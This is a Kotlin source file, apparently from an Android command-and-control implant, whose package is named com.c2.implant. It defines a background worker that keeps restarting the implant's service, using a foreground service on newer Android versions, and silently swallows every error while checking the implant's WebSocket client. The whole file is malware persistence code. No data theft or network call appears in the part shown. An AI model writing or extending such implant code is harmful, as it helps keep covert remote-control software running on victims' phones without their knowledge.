package com.c2.implant.worker

import android.content.Context
import android.content.Intent
import androidx.work.Worker
import androidx.work.WorkerParameters
import com.c2.implant.ImplantService
import com.c2.implant.net.WsClient
import com.c2.implant.receiver.WatchdogReceiver

class KeepAliveWorker(ctx: Context, params: WorkerParameters) :
    Worker(ctx, params) {

    override fun doWork(): Result {
        val app = applicationContext
        if (WatchdogReceiver.isActive(app) && ImplantService.instance == null) {
            try {
                val i = Intent(app, ImplantService::class.java)
                if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                    app.startForegroundService(i)
                } else {
                    app.startService(i)
                }
            } catch (_: Throwable) {}
        }
        try {
            val w = WsClient.get()
            if (w == null) {
                // WsClient is frozen; if it isn't initialized there is nothing
                // this worker can do beyond resuming the service.
            }
        } catch (_: Throwable) {}
        return Result.success()
    }
}